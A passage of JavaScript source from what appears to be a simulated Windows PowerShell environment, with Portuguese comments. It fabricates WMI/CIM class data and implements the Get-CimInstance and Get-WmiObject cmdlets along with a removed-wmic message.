      case 'win32_logicaldisk': return [mk('Win32_LogicalDisk', { DeviceID: 'C:', DriveType: 3, ProviderName: null, VolumeName: '', Size: Math.round(u.rootGB * GB), FreeSpace: Math.round(Math.max(0, u.rootGB - u.used) * GB), FileSystem: 'NTFS', VolumeSerialNumber: (hash('vol' + dev.id) % 0xffff).toString(16).toUpperCase() })];
      case 'win32_bios': return [mk('Win32_BIOS', { SMBIOSBIOSVersion: '2.3.5', Manufacturer: ven, Name: '2.3.5', SerialNumber: T.serial(dev.id, EQ[dev.model].vendor), Version: (ven === 'Dell Inc.' ? 'DELL   - 1072009' : 'INTEL  - 1') })];
      case 'win32_physicalmemory': { const n = Math.max(2, Math.min(32, Math.round(sp.ramGB / 64))); return Array.from({ length: n }, (_, i) => mk('Win32_PhysicalMemory', { Manufacturer: ['Samsung', 'SK Hynix', 'Micron Technology'][hash(dev.id) % 3], Banklabel: '', Configuredclockspeed: 4800, Devicelocator: (i % 2 ? 'B' : 'A') + (Math.floor(i / 2) + 1), Capacity: Math.round((sp.ramGB / n) * GB), Serialnumber: T.code('dimm' + dev.id + i, 8, '0123456789ABCDEF') })); }
      case 'win32_quickfixengineering': return W.hotfixes(c.env).map((h) => mk('Win32_QuickFixEngineering', { Source: host(dev), Description: h.desc, HotFixID: h.id, InstalledBy: 'NT AUTHORITY\\SYSTEM', InstalledOn: P.mkDate(h.at - (h.at % 24), 0) }));
      case 'win32_service': return W.services(c.env).map((s) => mk('Win32_Service', { ProcessId: s.run ? 1000 + hash(s.name) % 4000 : 0, Name: s.name, StartMode: s.start === 'Automatic' ? 'Auto' : s.start, State: s.run ? 'Running' : 'Stopped', Status: 'OK', ExitCode: s.run ? 0 : 1077, DisplayName: s.disp, PathName: /^(vmms|sshd)$/.test(s.name) ? 'C:\\Windows\\system32\\' + (s.name === 'sshd' ? 'OpenSSH\\sshd.exe' : 'vmms.exe') : 'C:\\Windows\\system32\\svchost.exe -k netsvcs -p', StartName: 'LocalSystem' }));
      case 'win32_process': return W.procs(c.env).map((p) => mk('Win32_Process', { ProcessId: p.pid, Name: p.pid === 0 ? 'System Idle Process' : p.path ? p.path.split('\\').pop() : p.name, HandleCount: p.handles, WorkingSetSize: p.ws * 1024, VirtualSize: p.pm * 1024 + 2199023255552, CommandLine: p.cmd || (p.path ? p.path : null), ExecutablePath: p.path, ParentProcessId: p.miner ? 1312 : p.loader ? 1312 : 904, CreationDate: P.mkDate(p.start, hash('st' + p.pid) % 3600) }));
      case 'win32_networkadapterconfiguration': return [mk('Win32_NetworkAdapterConfiguration', { ServiceName: 'VMSMP', Description: 'Hyper-V Virtual Ethernet Adapter', Index: 12, IPAddress: [T.primaryIp(state, dev) || '169.254.12.7'], DefaultIPGateway: [gwOf(T.primaryIp(state, dev)) || ''], DNSServerSearchOrder: ['1.1.1.1', '8.8.8.8'], DHCPEnabled: false, MACAddress: adapters(c.env).find((x) => x.virt).mac.replace(/-/g, ':'), IPEnabled: true })];
      case 'win32_diskdrive': return [mk('Win32_DiskDrive', { Partitions: 4, DeviceID: '\\\\.\\PHYSICALDRIVE0', Model: vdName(dev) + ' SCSI Disk Device', Size: Math.round(sp.storageGB * GB), Caption: vdName(dev) + ' SCSI Disk Device', Status: vdHealth(c.env).h === 'Healthy' ? 'OK' : 'Degraded' })];
      default: return null;
    }
  }
  const CIM_VIEWS = {
    Win32_OperatingSystem: ['SystemDirectory', 'Organization', 'BuildNumber', 'RegisteredUser', 'SerialNumber', 'Version'],
    Win32_ComputerSystem: ['Name', 'PrimaryOwnerName', 'Domain', 'TotalPhysicalMemory', 'Model', 'Manufacturer'],
    Win32_Processor: ['DeviceID', 'Name', 'Caption', 'MaxClockSpeed', 'SocketDesignation', 'Manufacturer'],
    Win32_LogicalDisk: ['DeviceID', 'DriveType', 'ProviderName', 'VolumeName', 'Size', 'FreeSpace'],
    Win32_BIOS: null,
    Win32_PhysicalMemory: ['Manufacturer', 'Banklabel', 'Configuredclockspeed', 'Devicelocator', 'Capacity', 'Serialnumber'],
    Win32_QuickFixEngineering: ['Source', 'Description', 'HotFixID', 'InstalledBy', 'InstalledOn'],
    Win32_Service: ['ProcessId', 'Name', 'StartMode', 'State', 'Status', 'ExitCode'],
    Win32_Process: ['ProcessId', 'Name', 'HandleCount', 'WorkingSetSize', 'VirtualSize'],
    Win32_NetworkAdapterConfiguration: ['ServiceName', 'DHCPEnabled', 'Index', 'Description'],
    Win32_DiskDrive: ['DeviceID', 'Caption', 'Partitions', 'Size', 'Model'],
  };
  for (const [n, cols] of Object.entries(CIM_VIEWS)) {
    VIEWS['cim:' + n] = cols ? { table: cols.map((k) => col(k, k, /Size|Memory|Space|Count|Id$|Speed|Capacity|Code/.test(k) && !/DeviceID/.test(k) ? 'r' : 'l')) } : { list: ['SMBIOSBIOSVersion', 'Manufacturer', 'Name', 'SerialNumber', 'Version'].map((k) => col(k)) };
  }
  def('Get-CimInstance', 'ClassName|Class:0 Filter Property Query Namespace ComputerName CimSession KeyOnly! Shallow!', (c) => {
    let cls = c.P.ClassName != null ? fmtValue(c.P.ClassName) : null;
    let filt = c.P.Filter != null ? fmtValue(c.P.Filter) : null;
    if (c.P.Query != null) { const m = /select\s+.+?\s+from\s+(\w+)(?:\s+where\s+(.+))?/i.exec(fmtValue(c.P.Query)); if (m) { cls = m[1]; filt = m[2] || null; } }
    if (!cls) return c.err({ msg: 'Cannot process command because of one or more missing mandatory parameters: ClassName.', kind: 'InvalidArgument', exc: 'ParameterBindingException', id: 'MissingMandatoryParameter' });
    let list = cimClass(c, cls);
    if (!list) return c.err({ msg: 'Invalid class ', cat: 'MetadataError: (root\\cimv2:' + cls + ':String) [' + c.spec.name + '], CimException', id: 'HRESULT 0x80041010,Microsoft.Management.Infrastructure.CimCmdlets.GetCimInstanceCommand' });
    if (filt) {
      const m = /^\s*(\w+)\s*(=|<>|!=|like)\s*'?([^']*)'?\s*$/i.exec(filt);
      if (m) list = list.filter((o) => { const v = fmtValue(P.getProp(o, m[1])); const want = m[3]; if (/like/i.test(m[2])) return new RegExp('^' + want.replace(/[.*+?^${}()|[\]\\]/g, '\\$&').replace(/%/g, '.*').replace(/_/g, '.') + '$', 'i').test(v); return (lower(v) === lower(want)) === (m[2] === '='); });
    }
    c.outAll(list);
  }, { alias: 'gcim', syn: 'Consulta WMI/CIM: Get-CimInstance Win32_OperatingSystem' });
  def('Get-WmiObject', 'Class:0 Property:1 Filter Query Namespace ComputerName List!', (c) => {
    const spec = P.CMD['get-ciminstance'];
    const saved = c.P;
    c.P = { ClassName: saved.Class, Filter: saved.Filter, Query: saved.Query };
    spec.fn(c);
    c.P = saved;
  }, { alias: 'gwmi', syn: 'WMI (versão antiga do Get-CimInstance)' });
  native('wmic', (c) => { c.outAll(["'wmic' is not recognized as an internal or external command,", 'operable program or batch file.']); c.note('(o WMIC foi removido do Windows Server 2025: use Get-CimInstance)'); c.exit = 1; });

  // Exporta utilidades usadas por windows.js
  Object.assign(W, { http, dnsLookup, nicDesc, kbOf, raidTool, adapters, events, publicIp, pendingKbs, kbSize, mp, vmState: VM_STATE, vdHealth, tcpConns });
})();
